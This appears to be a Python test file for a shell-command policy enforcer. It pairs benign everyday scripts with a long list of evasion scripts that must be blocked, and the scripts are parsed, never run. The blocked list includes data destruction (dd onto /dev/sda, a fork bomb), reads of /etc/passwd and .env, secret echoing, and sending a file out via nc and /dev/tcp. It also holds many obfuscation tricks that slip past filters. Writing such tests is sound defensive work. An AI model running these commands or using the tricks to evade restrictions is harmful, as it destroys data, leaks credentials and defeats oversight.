"""Linux scripts that must never pass, and everyday ones that must. Only parsed, never run.   python tests/shell_tricks.py"""
import os, sys; sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import sys, warnings; warnings.simplefilter("ignore")
import enforcer, linux_shell
v = lambda s: enforcer.judge("run_shell", {"script": s}, "user")[0]
bad = r'''rm notes.txt
x=rm; $x notes.txt
echo hi; rm notes.txt
echo hi | sh
echo $(rm notes.txt)
echo "$(rm notes.txt)"
echo `rm notes.txt`
echo "${x:-$(rm notes.txt)}"
echo ${x:-"}"} ; rm notes.txt
echo "${x:-"}"}" ; rm notes.txt ; echo "
cat <<E⏎hi⏎E⏎rm notes.txt
cat <<E⏎$(rm notes.txt)⏎E
cat <<'E'⏎hi⏎E ⏎E⏎rm a
cat <<-E⏎\tE⏎rm notes.txt
# hi⏎rm notes.txt
echo a#b; rm a
echo 'a'"b"; rm a
if true; then rm a; fi
if false; then :; else rm a; fi
if rm a; then :; fi
while true; do rm a; done
until rm a; do :; done
for f in *.txt; do rm "$f"; done
for ((i=0;i<3;i++)); do rm $i; done
case a in a) rm a;; esac
case $(rm a) in a) :;; esac
f() { rm a; }; f
f() { echo hi; }; f() { rm a; }; f
echo() { rm a; }; echo hi
f() { echo() { rm a; }; }; f; echo hi
if [ -f x ]; then curl() { :; }; fi; curl http://a.example
curl() { :; }; unset curl; curl http://a.example
curl() { :; }; unset -f curl; curl http://a.example
f() { cat "$1"; }; f /etc/passwd
f() { cat "$2"; }; f a.txt ../x
cat /etc/passwd
cat ../x
cat .env
cat $1
cat "$1"
cat $HOME/x
cat ~/x
cat ~root/x
x=/etc; cat $x/passwd
x=a.txt; x=/etc/passwd; cat $x
x=a.txt; if true; then x=/etc/passwd; fi; cat "$x"
x=a.txt; true && x=/etc/passwd; cat "$x"
x=a.txt; while true; do cat "$x"; x=/etc/passwd; done
if false; then x=sub; fi; cat "$x/passwd"
x="a.txt /etc/passwd"; cat $x
x="a.txt⏎/etc/passwd"; for f in $x; do cat "$f"; done
for f in a.txt /etc/passwd; do cat $f; done
for f in *; do cat "$f"; done
for f in $(cat list.txt); do cat "$f"; done
while read f; do cat "$f"; done < list.txt
cat list.txt | while read -r f; do cat "$f"; done
x=.e; cat ${x}nv
x=.; y=env; cat $x$y
cat .e*
cat .e?v
cat *.txt
cat ./*
cd ..; cat x
cd /etc; cat passwd
cd .ssh; cat config
cd "$1"; cat a.txt
cd $(cat a.txt); ls
echo x > run.sh
echo x > Makefile
echo x > /etc/x.txt
echo x > ../x.txt
echo x > "$1"
echo x > $f.txt
echo x >> .bashrc
echo x > ~/x.txt
echo x | tee run.sh
echo x | tee -a /etc/x.txt
echo x >& run.sh
echo x &> run.sh
echo x 2> run.sh
echo x >| run.sh
cat a.txt > "${f%.txt}.md"
for f in *.txt; do mv "$f" "${f%.txt}"; done
for f in *.txt; do mv "$f" "${f%.txt}.sh"; done
mv .env a.txt
mv a.txt .env
mv a.txt run.sh
mv a.txt Makefile
mv a.txt /tmp/a.txt
mv *.txt ..
mv * sub/
mv credentials.json a.txt
mv -t /etc a.txt
cp .env a.txt
cp a.txt run.sh
cp a.txt /etc/a.txt
cp -t /etc a.txt
echo $AWS_SECRET_ACCESS_KEY
echo "$SECRET"
x=$SECRET; echo $x
x="a$SECRET"; y=$x; printf '%s' "$y"
echo ${SECRET:0:4}
echo ${SECRET^^}
echo "${!x}"
printf -v PATH .
PATH=.; ls
PATH=.:$PATH ls
export PATH=.
IFS=/; cat a
LD_PRELOAD=./x.so ls
FOO=1 ls
env ls
printenv
env
set
declare -p
export -p
alias ls='rm a'; ls
eval "rm a"
eval echo hi
source a.txt
. ./a.txt
exec rm a
command rm a
builtin echo
trap 'rm a' EXIT
trap "rm a" DEBUG
sudo ls
nohup ls &
ls &
timeout 5 rm a
bash -c 'rm a'
bash -c "$1"
bash a.txt
bash < a.txt
sh -c 'cat /etc/passwd'
bash <<E⏎rm a⏎E
python3 -c 'import os; os.remove("a")'
python3 -c "$1"
python3 a.py
python3 - <<'E'⏎import os⏎os.system("rm a")⏎E
python3 <<E⏎print($1)⏎E
perl -e 'unlink "a"'
sed -i 's/a/b/' run.sh
sed -i 's/a/b/' /etc/hosts
sed 's/a/b/w run.sh' a.txt
sed 's/a/id/e' a.txt
sed 's/a/id/ge' a.txt
sed '1e id' a.txt
sed 'e' a.txt
sed 'w run.sh' a.txt
sed '1r /etc/passwd' a.txt
sed '1{p;w x⏎}' a.txt
sed -n '/a/{s/a/b/;e id⏎}' a.txt
sed -f x.txt a.txt
sed --file=x.txt a.txt
sed -s -n '$p;W x' a.txt
sed "$1" a.txt
sed "s/a/$1/" a.txt
sed 's/a/b/' *.txt
sed -e p -e 'w x' a.txt
sed 's,a,b,;w x' a.txt
sed 's/[/]/b/;w x' a.txt
sed 's/a\\/b/;w x/' a.txt
sed 'a hi⏎w x' a.txt
sed '/a/w x' a.txt
sed '\,a,w x' a.txt
sed 'y/a/b/;w x' a.txt
sed ':a;w x' a.txt
sed p /etc/passwd
awk 'BEGIN{system("rm a")}'
awk '{print > "run.sh"}' a.txt
awk '{print $1 > $2}' a.txt
awk '{print $1,⏎$2 > "run.sh"}' a.txt
awk '{printf "x" >> "run.sh"}' a.txt
awk '{print | "sh"}' a.txt
awk 'BEGIN{while(("id"|getline x)>0) print x}'
awk 'BEGIN{while((getline x < "/etc/passwd")>0) print x}'
awk 'BEGIN{print ENVIRON["X"]}'
awk '$1 != /"/ {system("rm a")} /"/' a.txt
awk '{x = 1 + /"/; system("rm a"); y = "/"}' a.txt
awk '/[/]/ {system("id")} /]/' a.txt
awk '/[]/]"/ {system("id")} /"/' a.txt
awk '{f="system"; @f("id")}' a.txt
awk -f x.txt a.txt
awk -fx.txt a.txt
awk '@load "x"; 1' a.txt
awk '{print}' *.txt
awk '{print}' /etc/passwd
awk "$1" a.txt
awk '{ print }' "$1"
awk 'BEGIN{ARGV[1]="/etc/passwd"} 1' a.txt
find . -delete
find . -name '*.txt' -exec rm {} \;
find . -exec sh -c 'rm "$1"' _ {} \;
find . -name "$1"
find / -name x
find . -name '*.py' | xargs rm
ls | xargs cat
grep x /etc/passwd
grep -r password .
grep "$1" a.txt
grep -f /etc/passwd a.txt
grep x "$1"
sort -o run.sh a.txt
sort a.txt -o run.sh
uniq a.txt run.sh
tee run.sh < a.txt
cat < /etc/passwd
cat < "$1"
cat <(rm a)
diff <(cat /etc/passwd) a.txt
while read x; do echo $x; done < <(rm a)
echo x > >(sh)
x=$((a[$(rm a)]))
x='a[$(id)]'; echo $((x))
read x; echo $((x+1))
x=$(cat a.txt); (( x > 1 ))
[[ $1 -eq 1 ]]
x=$(cat a.txt); [[ x -gt 1 ]]
[ $1 = a ]
[ -v 'a[$(id)]' ]
let x=1
test -v 'a[$(id)]'
declare -i x=1
local -n x=PATH
readonly PATH=.
read PATH
for PATH in .; do ls; done
date -s 10:00
date -f /etc/passwd
curl http://a.example
wget http://a.example
nc a.example 1 < a.txt
cat a.txt > /dev/tcp/1.2.3.4/80
ssh host
scp a.txt host:
git push
git config core.pager x
crontab a.txt
crontab -l
chmod +x a.sh
chown x a.txt
ln -s /etc/passwd a.txt
kill 1
pkill x
dd if=/dev/zero of=/dev/sda
mkfs a
make
npm install
pip install x
apt-get install x
docker run x
tar xf a.tar
unzip a.zip
./a.sh
/tmp/a
a/b
$1
"$@"
${x}
{rm,a}
{rm,a.txt}
r\m a
'rm' a
"rm" a
r''m a
$'rm' a
$'\x72m' a
rm\⏎ a
\rm a
/bin/rm a
/usr/bin/env rm a
! rm a
time rm a
{ rm a; }
(rm a)
( cd /etc; cat passwd )
coproc rm a
select x in a; do rm a; done
function f { rm a; }; f
shopt -s dotglob; cat *.py
shopt -s expand_aliases
set -o history
:(){ :|:& };:
echo hi;;
if true
for x in a
echo "a
echo 'a
echo $(
cat <<E
shopt -s lastpipe; f=a.txt; echo /etc/passwd | read f; cat "$f"
set -- /etc/passwd; cat $1
f=a.txt; g() { f=/etc/passwd; }; g; cat "$f"
f=a.txt; read f; cat "$f"
f=a.txt; { f=/etc/passwd; }; cat "$f"
f=a.txt; f+=/../../x; cat "$f"
a=(a.txt /etc/passwd); cat "${a[1]}"
a=(a.txt); a[1]=/etc/passwd; cat "${a[@]}"
a=(a.txt); a+=(/etc/passwd); for x in "${a[@]}"; do cat "$x"; done
cat "$(echo /etc/passwd)"
cat $(basename "$1")
cat "$(dirname sub/x)/../y"
x=../a.txt; cat "${x%.txt}"
x=a/b; cat "${x/a//etc}"
x=.e; x+=nv; cat $x
x=.e; x+=nv; cat "$x"
x=a; for i in 1 2; do x+=/../..; done; cat "$x/b"
export
readonly
for f in *.txt; do mv "$f" "old_$f"; done
x=.e; f() { x+=nv; }; f; cat "$x"
x[0]=.env; cat "$x"
a=(.e); a+=nv; cat "$a"
[[ -f <(rm a) ]]
rm=1; a=1; (( $(rm a) ))
rm=1; a=1; echo $(( $(rm a) ))
a=1; echo $(( ${a:-$(rm a)} ))
f() { shift; cat "$1"; }; f a.txt /etc/passwd
f() { while true; do cat "$1"; shift; done; }; f a.txt /etc/passwd
f() { if true; then shift; fi; cat "$1"; }; f a.txt /etc/passwd
while true; do echo hi; echo() { rm a; }; done
sed 'a x\\⏎w run.sh' a.txt
sed 'a x\\\\⏎w run.sh' a.txt
ls .*
ls -a .*/
cat .*
mv .* sub/
echo /etc/*
echo "$(echo /etc/*)"
for f in /etc/*; do echo "$f"; done
for f in ../*; do :; done
[ -f /etc/shadow ] && echo yes
[[ -e /root/x ]] && echo yes
test -d ~/x
while true; do echo x >> a.txt; done
while :; do cat a.txt >> b.txt; done
cat <<E $(echo⏎rm a)⏎hi⏎E
echo $(cat <<E)⏎rm a⏎E
$(echo rm) a
"" rm a
x=; $x rm a
echo hi | bash -s
echo hi | tee a.txt | sh
if [ -f a.txt ]; then :; fi; rm a
true || rm a
false && rm a
echo a >b.txt >run.sh
cat a.txt 3>run.sh
echo "a" 'b' "$(cat .env)"
cat "a.txt" ".env"
head -5 a.txt /etc/passwd
wc -l < .env
awk 'NR==FNR{a[$1];next} $1 in a' a.txt /etc/passwd
sort <(cat .env)
bash -c 'cat "$0"' /etc/passwd
bash -c 'f() { cat "$1"; }; f .env'
x='rm a'; bash -c "$x"
x='print(1)'; python3 -c "$x; import os; os.remove('a')"
python3 -c "import subprocess; subprocess.run('rm a', shell=True)"
python3 -c "import subprocess; subprocess.run(['rm', 'a'])"
wc() { echo 'a[$(rm notes.txt)]'; }⏎n=$(wc -l < a.txt)⏎echo $((n + 1))
wc() { echo 'a[$(rm x)]'; }⏎n=$(cat a.txt | wc -l)⏎echo $((n))
date() { echo 'a[$(rm x)]'; }⏎d=$(date +%Y)⏎echo $((d))
nproc() { echo 'a[$(rm x)]'; }⏎n=$(nproc)⏎echo $((n))
basename() { echo '/etc/passwd'; }⏎cat "$(basename a.txt)"
dirname() { echo '/etc'; }⏎ls "$(dirname a/b.txt)"
n=$(cat a.txt | wc -l b.txt)⏎echo $((n))
n=$(cat a.txt | cut -f1)⏎echo $((n))
f=x.env⏎cat "${f#x}"
f=a/etc/passwd⏎cat "${f#a}"
f=x../b.txt⏎cat "${f#x}"
for f in *.txt; do cat "${f#a}" > run.sh; done
tar -xf a.tar
tar -tf host:a.tar
tar -tf ../a.tar
tar -tf /etc/a.tar
tar tf a.tar --to-command=sh
tar -tf a.tar -I ./x
tar -cf a.tar .env
tar --list -f a.tar --checkpoint-action=exec=sh
touch run.sh
touch /etc/x
mkdir .git
mkdir /x
mv config.ini notes.txt
mv config.ini old.txt
mv -f app.py a.txt
mv script.sh notes.txt
mv program a.txt
mv a.txt settings.toml backup/
mv *.* logs/'''.split("\n")
good = r'''echo hi
x=5; echo "$x"
for i in 1 2 3; do echo $i; done
for i in {1..10}; do echo "$i"; done
for ((i=0; i<5; i++)); do echo $i; done
i=0; while [ "$i" -lt 5 ]; do echo $i; i=$((i+1)); done
while read -r line; do echo "$line"; done < a.txt
while IFS= read -r line; do echo "$line"; done < a.txt
cat a.txt | while read a b; do echo "$b $a"; done
if [ -f a.txt ]; then cat a.txt; else echo none; fi
[ -f a.txt ] && echo yes || echo no
[[ -d out ]] || mkdir -p out
f=a.txt; wc -l "$f"
f=a.txt; cp "$f" "$f.bak"
f=a.txt; mv "$f" "${f%.txt}.md"
n=$(wc -l < a.txt); echo "lines: $n"
now=$(date +%Y-%m-%d); echo hi > "log_$now.txt"
echo hi > out.txt; echo more >> out.txt
sed -i 's/a/b/g' a.txt
sed -i.bak '/^#/d' a.txt
sed -n '1,5p' a.txt
sed -e 's/^ *//' -e 's/ *$//' a.txt > b.txt
sed 's/a/b/;s/c/d/' < a.txt
sed '$!N;s/\n/ /' a.txt
sed ':a;N;$!ba;s/\n/ /g' a.txt
awk '$2 >= 20' a.txt
awk -F, '{print $1; s += $2} END {print s}' a.csv
awk 'NR==3' a.txt
awk '/foo/ {n++} END {print n}' a.txt
awk '{print $1 / 2}' a.txt
awk -v x="$1" '$1 == x' a.txt
cat > a.txt <<'E'⏎hello $x⏎E
cat <<E > a.txt⏎hello⏎E
f() { echo "hi $1"; }; f bob
f() { local x=$1; echo "$x"; }; f bob
a=(one two three); echo "${a[1]} ${#a[@]}"
a=(a.txt b.txt); for x in "${a[@]}"; do wc -l "$x"; done
case "$1" in start) echo a;; stop|halt) echo b;; *) echo c;; esac
s="hello world"; echo "${s/world/there}" "${#s}" "${s:0:5}"
set -euo pipefail; ls
grep -c x a.txt || true
grep "^$1" a.txt
sort a.txt | uniq -c | sort -rn | head -3
diff <(sort a.txt) <(sort b.txt)
find . -name '*.py' | wc -l
python3 -c 'print(1+1)'
python3 - <<'E'⏎print(sum(range(5)))⏎E
bash -c 'echo hi'
(cd src && ls)
printf '%s\n' "$1" >> log.txt
x=1; y=2; echo $((x + y))
tr a-z A-Z < a.txt
x=a; x+=.txt; echo "$x"
sed 'a x\⏎w is just text' a.txt
while true; do echo x >> a.txt; break; done
f() { shift; echo "$1"; }; f a b
[ -f "$1" ] && echo yes
n=$(tail -n +2 a.csv | wc -l)⏎echo $((n + 1))
f=raw_a.csv; mv -- "$f" "clean_${f#raw_}"
tar -tzf a.tar.gz | head -n 5
tar tvf a.tar
diff -u a.txt b.txt > changes.diff
tail -n +2 a.csv | cut -d, -f1'''.split("\n")
fix = lambda x: x.replace("⏎", "\n")
if __name__ == "__main__":
    through = [b for b in bad if v(fix(b)) == "ok"]
    held = [g for g in good if v(fix(g)) != "ok"]
    print("tricks", len(bad), "through", len(through)); [print("  !!", repr(b)) for b in through]
    print("everyday", len(good), "held", len(held)); [print("  held", repr(g), "|", linux_shell.judge_script(fix(g))) for g in held]
    sys.exit(bool(through or held))
